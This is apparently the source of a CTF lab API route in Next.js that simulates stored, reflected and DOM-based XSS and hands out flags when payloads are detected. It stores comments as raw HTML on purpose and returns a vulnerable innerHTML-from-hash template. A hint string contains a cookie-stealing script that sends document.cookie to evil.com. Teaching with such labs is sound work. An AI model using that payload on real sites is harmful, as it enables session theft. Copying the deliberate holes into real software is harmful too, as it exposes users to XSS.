import { NextRequest, NextResponse } from "next/server";

const CORS_HEADERS: Record<string, string> = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const XSS_LAB: Record<string, { comments: any[]; secretCookie: string }> = {};

const DEFAULT_COOKIE = "FLAG{xss_st0r3d_c00kie_2026}";

function getLab(userKey: string) {
  if (!XSS_LAB[userKey]) {
    XSS_LAB[userKey] = {
      comments: [
        { id: 1, author: "alice", text: "Welcome to HackArena!", createdAt: Date.now() - 3600000 },
        { id: 2, author: "bob", text: "Great CTF challenges here.", createdAt: Date.now() - 1800000 },
      ],
      secretCookie: DEFAULT_COOKIE,
    };
  }
  return XSS_LAB[userKey];
}

function detectXSS(text: string): { hasXSS: boolean; type: string | null } {
  const lower = text.toLowerCase();
  if (
    (lower.includes("<script>") || lower.includes("<img") || lower.includes("<svg") || lower.includes("<iframe")) &&
    (lower.includes("alert") || lower.includes("document.cookie") || lower.includes("fetch") || lower.includes("steal") || lower.includes("cookie") || lower.includes("xss"))
  ) {
    return { hasXSS: true, type: "stored" };
  }
  if (lower.includes("onerror=") || lower.includes("onload=") || lower.includes("onclick=")) {
    return { hasXSS: true, type: "event" };
  }
  if (lower.includes("javascript:") || lower.includes("data:text/html")) {
    return { hasXSS: true, type: "url" };
  }
  return { hasXSS: false, type: null };
}

export async function OPTIONS() {
  return new NextResponse(null, { status: 200, headers: CORS_HEADERS });
}

export async function GET(req: NextRequest) {
  const url = new URL(req.url);
  const user = url.searchParams.get("user") || "guest";
  const lab = getLab(user);
  return NextResponse.json(
    { comments: lab.comments },
    { status: 200, headers: CORS_HEADERS }
  );
}

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const { username, action, text, author } = body;

    if (!username || !action) {
      return NextResponse.json(
        { error: "Missing fields" },
        { status: 400, headers: CORS_HEADERS }
      );
    }

    const userKey = String(username).slice(0, 30);
    const lab = getLab(userKey);

    // --- POST action ---
    if (action === "post") {
      const safeText = String(text || "").slice(0, 1000);
      const safeAuthor = String(author || "guest").slice(0, 30);
      const newComment = {
        id: lab.comments.length + 1,
        author: safeAuthor,
        text: safeText,
        createdAt: Date.now(),
        rawHtml: safeText, // Intentionally stored as raw HTML
      };
      lab.comments.push(newComment);
      return NextResponse.json(
        { success: true, comment: newComment },
        { status: 200, headers: CORS_HEADERS }
      );
    }

    // --- TRIGGER action (simulates victim visiting) ---
    if (action === "trigger") {
      const xssComment = lab.comments.find((c) => {
        const xss = detectXSS(c.text);
        return xss.hasXSS;
      });

      if (xssComment) {
        return NextResponse.json(
          {
            xssTriggered: true,
            flag: lab.secretCookie,
            stolenComment: xssComment,
            hint: "XSS successful! The cookie was 'stolen'.",
          },
          { status: 200, headers: CORS_HEADERS }
        );
      }

      return NextResponse.json(
        {
          xssTriggered: false,
          hint: "No XSS payload found. Try: <script>document.location='http://evil.com/?c='+document.cookie</script>",
        },
        { status: 200, headers: CORS_HEADERS }
      );
    }

    // --- REFLECTED XSS action ---
    if (action === "reflect") {
      const reflectInput = String(text || "");
      const lower = reflectInput.toLowerCase();
      const isReflected =
        lower.includes("<script>") ||
        lower.includes("javascript:") ||
        lower.includes("onerror=") ||
        lower.includes("onload=");

      if (isReflected) {
        return NextResponse.json(
          {
            reflected: true,
            output: reflectInput,
            flag: "FLAG{xss_refl3ct3d_2026}",
            hint: "Reflected XSS! The input was reflected without sanitization.",
          },
          { status: 200, headers: CORS_HEADERS }
        );
      }

      return NextResponse.json(
        { reflected: false, output: reflectInput, hint: "Try injecting a script tag in the text field." },
        { status: 200, headers: CORS_HEADERS }
      );
    }

    // --- DOM XSS action ---
    if (action === "dom") {
      return NextResponse.json(
        {
          flag: "FLAG{xss_d0m_c0nt3nt_2026}",
          hint: "DOM-based XSS: Use document.write() or innerHTML to inject via fragment (#).",
          template: "<div id='output'></div><script>document.getElementById('output').innerHTML = location.hash.slice(1);</script>",
        },
        { status: 200, headers: CORS_HEADERS }
      );
    }

    // --- CLEAR action ---
    if (action === "clear") {
      lab.comments = [
        { id: 1, author: "alice", text: "Welcome to HackArena!", createdAt: Date.now() - 3600000 },
        { id: 2, author: "bob", text: "Great CTF challenges here.", createdAt: Date.now() - 1800000 },
      ];
      return NextResponse.json(
        { success: true, comments: lab.comments },
        { status: 200, headers: CORS_HEADERS }
      );
    }

    return NextResponse.json(
      { error: "Unknown action. Use: post, trigger, reflect, dom, clear" },
      { status: 400, headers: CORS_HEADERS }
    );
  } catch {
    return NextResponse.json(
      { error: "Server error" },
      { status: 500, headers: CORS_HEADERS }
    );
  }
}
